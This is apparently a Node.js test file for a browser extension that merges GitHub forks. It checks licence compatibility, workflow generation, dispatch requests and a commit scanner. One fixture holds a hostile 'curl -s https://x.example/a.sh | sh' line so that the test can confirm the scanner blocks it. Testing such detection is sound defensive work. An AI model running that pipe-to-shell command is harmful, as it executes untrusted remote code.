// Combining forks: the licence check, the workflow file, the start request, the result, and the background's gate.
const test = require("node:test");
const assert = require("node:assert");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const { spawnSync } = require("node:child_process");
const C = require("../combinelib.js");
const S = require("../synclib.js");
const Policy = require("../policy.js");
const { boot, response, EXT_URL } = require("./fake-browser.js");

const DIR = path.join(__dirname, "..");
const WORKFLOW = C.buildWorkflow(fs.readFileSync(path.join(DIR, "workflows", "fork-scout-combine.yml"), "utf8"), fs.readFileSync(path.join(DIR, "workflows", "combine.sh"), "utf8"));
const SCRIPT = fs.readFileSync(path.join(DIR, "workflows", "combine.sh"), "utf8");
const sha = (c) => c.repeat(40);

// ---- licences

test("licence check: what can go into what", () => {
  const level = (p, t) => C.licenceCheck(p, t).level;
  assert.strictEqual(level("MIT", "MIT"), "ok");
  assert.strictEqual(level("MIT", "GPL-3.0"), "ok");
  assert.strictEqual(level("Apache-2.0", "MIT"), "ok");
  assert.strictEqual(level("GPL-3.0", "MIT"), "block");
  assert.strictEqual(level("AGPL-3.0", "Apache-2.0"), "block");
  assert.strictEqual(level("GPL-3.0", "GPL-2.0"), "block");
  assert.strictEqual(level("Apache-2.0", "GPL-2.0"), "block");
  assert.strictEqual(level("GPL-2.0", "GPL-3.0"), "warn");
  assert.strictEqual(level("AGPL-3.0", "GPL-3.0"), "warn");
  assert.strictEqual(level("MPL-2.0", "MIT"), "warn");
  assert.strictEqual(level("unrecognised", "MIT"), "warn");
  assert.strictEqual(level("none", "MIT"), "block");
  assert.strictEqual(C.licenceCheck("none", "MIT").final, undefined, "a fork without a licence can be accepted (with the author's permission)");
  assert.strictEqual(C.licenceCheck("MIT", "none").final, true, "an original without a licence cannot be combined into at all");
  assert.match(C.licenceCheck("GPL-3.0", "MIT").text, /would make the combined project GPL/);
});

// ---- the workflow file

test("the combine workflow carries the script unchanged, uses only GitHub's built-in token, and pastes nothing into its text", () => {
  assert.strictEqual(C.workflowVersion(WORKFLOW), C.VERSION);
  const run = WORKFLOW.slice(WORKFLOW.indexOf("        run: |\n") + "        run: |\n".length);
  assert.strictEqual(run.split("\n").map((l) => l.replace(/^ {10}/, "")).join("\n").replace(/\n+$/, ""), SCRIPT.replace(/\n+$/, ""));
  assert.ok(!run.includes("${{"));
  assert.ok(!WORKFLOW.includes("secrets."), "no personal token: pushes must not start the fork's other workflows");
  assert.match(WORKFLOW, /^on:\n {2}workflow_dispatch:/m);
  assert.ok(!/^ {2}(push|schedule|pull_request)/m.test(WORKFLOW), "it runs only when fork-scout starts it");
  assert.throws(() => C.buildWorkflow("name: x\n", SCRIPT));
});
const ruby = spawnSync("ruby", ["-ryaml", "-e", "1"]).status === 0;
test("the combine workflow is valid YAML whose run block is the script", { skip: !ruby && "ruby is not installed" }, () => {
  const file = path.join(fs.mkdtempSync(path.join(os.tmpdir(), "fs-cwf-")), "wf.yml");
  fs.writeFileSync(file, WORKFLOW);
  const r = spawnSync("ruby", ["-ryaml", "-rjson", "-e", 'y = YAML.load_file(ARGV[0]); puts JSON.generate(y["jobs"]["combine"]["steps"][1]["run"])', file], { encoding: "utf8" });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.strictEqual(JSON.parse(r.stdout).trimEnd(), SCRIPT.trimEnd());
});

// ---- requests and results

test("the start request: pinned heads, checked values, a fork-scout branch name", () => {
  const body = C.dispatchBody({ ref: "main", base: "main", id: "abc123def456", dryRun: false,
    picks: [{ fork: "alice/proj", head: sha("a"), commits: "all", licence: "MIT", scan: "no red flags" }, { fork: "bob/proj", head: sha("b"), commits: [sha("c")], licence: "GPL-3.0; x", scan: "ok" }] });
  assert.strictEqual(body.return_run_details, true);
  assert.deepStrictEqual([body.inputs.target, body.inputs.dry_run, body.inputs.request_id], ["fork-scout/combine-abc123def456", "false", "abc123def456"]);
  const picks = JSON.parse(body.inputs.picks);
  assert.deepStrictEqual(picks[1], { fork: "bob/proj", head: sha("b"), commits: [sha("c")], licence: "GPL-3.0 x", scan: "ok" });
  for (const bad of [[], [{ fork: "../x", head: sha("a"), commits: "all" }], [{ fork: "a/b", head: "short", commits: "all" }], [{ fork: "a/b", head: sha("a"), commits: [] }],
    Array.from({ length: 21 }, () => ({ fork: "a/b", head: sha("a"), commits: "all" }))]) {
    assert.throws(() => C.picksInput(bad), JSON.stringify(bad).slice(0, 60));
  }
});
test("reading the result back: only combine results, values cleaned", () => {
  const note = (o) => [{ title: "fork-scout-result", message: JSON.stringify(o) }];
  const r = C.parseResult(note({ kind: "combine", status: "partial", branch: "fork-scout/combine-x", pr_url: "javascript:x", picks: [
    { fork: "a/b", mode: "chosen", status: "partial", applied: 2, total: 3, skipped: [{ sha: sha("d"), files: ["app.txt"] }], clash_files: [] }] }));
  assert.strictEqual(r.status, "partial");
  assert.strictEqual(r.prUrl, "");
  assert.match(C.describePick(r.picks[0]), /2 of 3 copied; 1 left out/);
  assert.strictEqual(C.parseResult(note({ kind: "sync", status: "clean" })), null);
  assert.strictEqual(C.parseResult(note({ kind: "combine", status: "weird" })), null);
});
test("policy: the combine workflow gets the same exact shapes as sync, and nothing else", () => {
  assert.ok(Policy.isSyncWrite("PUT", "/repos/me/proj/contents/.github/workflows/fork-scout-combine.yml"));
  assert.ok(Policy.isSyncWrite("POST", "/repos/me/proj/actions/workflows/fork-scout-combine.yml/dispatches"));
  assert.ok(Policy.isSyncRead("/repos/me/proj/actions/workflows/fork-scout-combine.yml/runs?per_page=5"));
  assert.ok(!Policy.isSyncWrite("PUT", "/repos/me/proj/contents/.github/workflows/fork-scout-other.yml"));
  assert.ok(!Policy.isSyncWrite("POST", "/repos/orig/proj/pulls/1/merge"));
});

// ---- the background worker

const ownPage = { url: `${EXT_URL}combine.html`, origin: "chrome-extension://fakeid" };
const HEAD_A = sha("a");
const HEAD_B = sha("b");
const C1 = sha("1");
const C2 = sha("2");

/** A fake GitHub: orig/proj (MIT), the user's fork me/proj, and forks alice/proj (MIT) and gpl/proj (GPL-3.0). */
function fakeGithub(s = {}) {
  const state = { hasFork: true, installed: WORKFLOW, writeLogin: "me", aliceHead: HEAD_A, c2patch: "@@\n+console.log(1)", ...s };
  return (url, init) => {
    const p = url.replace("https://api.github.com", "");
    const auth = init.headers && init.headers.Authorization;
    if ((init.method || "GET") !== "GET") {
      if (p.endsWith("/dispatches")) return response(200, { workflow_run_id: 55 });
      if (p.endsWith("/forks")) return response(202, { full_name: "me/proj" });
      return response(201, { commit: { sha: "c" } });
    }
    if (p === "/user") return response(200, { login: auth === "Bearer WRITE" ? state.writeLogin : "me" });
    if (p === "/repos/orig/proj") return response(200, { full_name: "orig/proj", default_branch: "main", license: { spdx_id: "MIT" } });
    if (p === "/repos/me/proj") return state.hasFork ? response(200, { full_name: "me/proj", default_branch: "main", parent: { full_name: "orig/proj" }, permissions: { push: true } }) : response(404, {});
    if (p === "/repos/me/proj/contents/.github/workflows/fork-scout-combine.yml") return state.installed ? response(200, { sha: "w", content: S.toBase64(state.installed) }) : response(404, {});
    if (p === "/repos/me/proj/actions/workflows/fork-scout-combine.yml") return response(200, { state: "active" });
    if (p.startsWith("/repos/me/proj/actions/workflows/fork-scout-combine.yml/runs")) return response(200, { workflow_runs: [] });
    const fork = /^\/repos\/(alice|gpl|stranger)\/proj$/.exec(p);
    if (fork) return response(200, { full_name: `${fork[1]}/proj`, default_branch: "main", owner: { login: fork[1] }, license: { spdx_id: fork[1] === "gpl" ? "GPL-3.0" : "MIT" },
      parent: { full_name: fork[1] === "stranger" ? "someone/else" : "orig/proj" } });
    if (p === "/repos/alice/proj/commits/main") return response(200, { sha: state.aliceHead });
    if (p === "/repos/gpl/proj/commits/main") return response(200, { sha: HEAD_B });
    if (/^\/repos\/orig\/proj\/compare\/main\.\.\.(alice|gpl):main$/.test(p)) return response(200, { ahead_by: 2, behind_by: 0,
      commits: [{ sha: C1, parents: [{ sha: "x" }], commit: { message: "add a\n\nbody", author: { name: "Alice" } } }, { sha: C2, parents: [{ sha: C1 }], commit: { message: "tweak", author: { name: "Alice" } } }],
      files: [{ filename: "a.txt", status: "added", changes: 1, sha: "f1", patch: "@@\n+a" }] });
    if (p === `/repos/alice/proj/commits/${C1}`) return response(200, { files: [{ filename: "a.txt", status: "added", changes: 1, patch: "@@\n+a" }] });
    if (p === `/repos/alice/proj/commits/${C2}`) return response(200, { files: [{ filename: "b.sh", status: "added", changes: 1, patch: state.c2patch }] });
    return response(404, {});
  };
}
const settings = { sites: [{ id: "github.com" }, { id: "acme.ghe.com" }], tokens: { "github.com": { read: "READ", sync: "SYNC", write: "WRITE" }, "acme.ghe.com": { sync: "X" } } };
const call = (b, msg) => b.call({ site: "github.com", repo: "orig/proj", ...msg }, ownPage);

test("combine status: your fork, the workflow, and each pick with its licence, commits and scan", async () => {
  const b = boot({ local: settings, route: fakeGithub() });
  const st = await call(b, { type: "combine-status", forks: ["alice/proj", "gpl/proj", "stranger/proj"] });
  assert.ok(st.ok, st.error);
  assert.strictEqual(st.dest.repo, "me/proj");
  assert.deepStrictEqual([st.workflow.ours, st.workflow.current, st.workflow.state], [true, true, "active"]);
  assert.deepStrictEqual(JSON.parse(JSON.stringify(st.picks.map((p) => p.error ? `error:${p.fork}` : `${p.fork}:${p.licenceCheck.level}:${p.commits.length}`))), ["alice/proj:ok:2", "gpl/proj:block:2", "error:stranger/proj"]);
  assert.strictEqual(st.picks[0].head, HEAD_A);
});

test("a fork of a fork is not used as the destination (the workflow would start from a different project)", async () => {
  const route = fakeGithub();
  const b = boot({ local: settings, route: (url, init) => (url === "https://api.github.com/repos/me/proj"
    ? response(200, { full_name: "me/proj", default_branch: "main", parent: { full_name: "middle/proj" }, source: { full_name: "orig/proj" }, permissions: { push: true } })
    : route(url, init)) });
  const st = await call(b, { type: "combine-status", forks: [] });
  assert.ok(st.ok, st.error);
  assert.strictEqual(st.dest, null);
});

test("combining into an Enterprise site is refused, with the policy reason", async () => {
  const b = boot({ local: settings, route: fakeGithub() });
  const r = await b.call({ type: "combine-plan", site: "acme.ghe.com", repo: "orig/proj", action: "create", picks: [] }, ownPage);
  assert.match(r.error, /company policy/);
  assert.strictEqual(b.calls.length, 0);
});

const pickA = (o = {}) => ({ fork: "alice/proj", head: HEAD_A, commits: "all", ...o });
test("create: pins each fork to the head shown, and refuses if it has moved since", async () => {
  let b = boot({ local: settings, route: fakeGithub() });
  const plan = await call(b, { type: "combine-plan", action: "create", picks: [pickA()] });
  assert.ok(plan.ok, plan.error);
  const body = JSON.parse(plan.steps[0].body);
  assert.deepStrictEqual(JSON.parse(body.inputs.picks), [{ fork: "alice/proj", head: HEAD_A, commits: "all", licence: "MIT", scan: "no red flags" }]);
  assert.strictEqual(body.inputs.dry_run, "false");
  const res = await b.call({ type: "sync-run", site: "github.com", planId: plan.planId }, ownPage);
  assert.deepStrictEqual([res.ok, res.runId], [true, 55]);
  const post = b.calls.find((x) => x.init.method === "POST");
  assert.strictEqual(post.url, "https://api.github.com/repos/me/proj/actions/workflows/fork-scout-combine.yml/dispatches");
  assert.strictEqual(post.init.headers.Authorization, "Bearer SYNC");
  b = boot({ local: settings, route: fakeGithub({ aliceHead: sha("9") }) });
  const moved = await call(b, { type: "combine-plan", action: "create", picks: [pickA()] });
  assert.match(moved.error, /changed since you looked/);
});

test("licence: a blocked combination needs explicit acceptance", async () => {
  const b = boot({ local: settings, route: fakeGithub() });
  const pickG = { fork: "gpl/proj", head: HEAD_B, commits: "all" };
  const refused = await call(b, { type: "combine-plan", action: "check", picks: [pickG] });
  assert.match(refused.error, /would make the combined project GPL/);
  const accepted = await call(b, { type: "combine-plan", action: "check", picks: [{ ...pickG, acceptLicence: true }] });
  assert.ok(accepted.ok, accepted.error);
});

test("chosen commits are scanned one by one: a serious line in one of them blocks it", async () => {
  const bad = ["curl -s https://x.example/a.sh", "sh"].join(" | ");
  const b = boot({ local: settings, route: fakeGithub({ c2patch: `@@\n+${bad}` }) });
  const onlyC1 = await call(b, { type: "combine-plan", action: "check", picks: [pickA({ commits: [C1] })] });
  assert.ok(onlyC1.ok, onlyC1.error);
  assert.deepStrictEqual(JSON.parse(JSON.parse(onlyC1.steps[0].body).inputs.picks)[0].commits, [C1]);
  const withC2 = await call(b, { type: "combine-plan", action: "check", picks: [pickA({ commits: [C1, C2] })] });
  assert.match(withC2.error, /serious flags in what would be copied/);
  const notOwn = await call(b, { type: "combine-plan", action: "check", picks: [pickA({ commits: [sha("f")] })] });
  assert.match(notOwn.error, /choose commits from its own list/);
});

test("forking the original needs both tokens to belong to the same account, and uses the forking token", async () => {
  let b = boot({ local: settings, route: fakeGithub({ hasFork: false, writeLogin: "someone-else" }) });
  let plan = await call(b, { type: "combine-plan", action: "fork-original", picks: [] });
  assert.match(plan.error, /different accounts/);
  b = boot({ local: settings, route: fakeGithub({ hasFork: false }) });
  plan = await call(b, { type: "combine-plan", action: "fork-original", picks: [] });
  assert.ok(plan.ok, plan.error);
  assert.strictEqual(plan.steps[0].url, "https://api.github.com/repos/orig/proj/forks");
  await b.call({ type: "sync-run", site: "github.com", planId: plan.planId }, ownPage);
  const post = b.calls.find((x) => x.init.method === "POST");
  assert.strictEqual(post.init.headers.Authorization, "Bearer WRITE");
});

test("setup adds exactly the combine workflow file", async () => {
  const b = boot({ local: settings, route: fakeGithub({ installed: null }) });
  const plan = await call(b, { type: "combine-plan", action: "install", picks: [] });
  assert.ok(plan.ok, plan.error);
  assert.strictEqual(plan.workflowText, WORKFLOW);
  await b.call({ type: "sync-run", site: "github.com", planId: plan.planId }, ownPage);
  const put = b.calls.find((x) => x.init.method === "PUT");
  assert.strictEqual(put.url, "https://api.github.com/repos/me/proj/contents/.github/workflows/fork-scout-combine.yml");
  assert.strictEqual(S.fromBase64(JSON.parse(put.init.body).content), WORKFLOW);
});
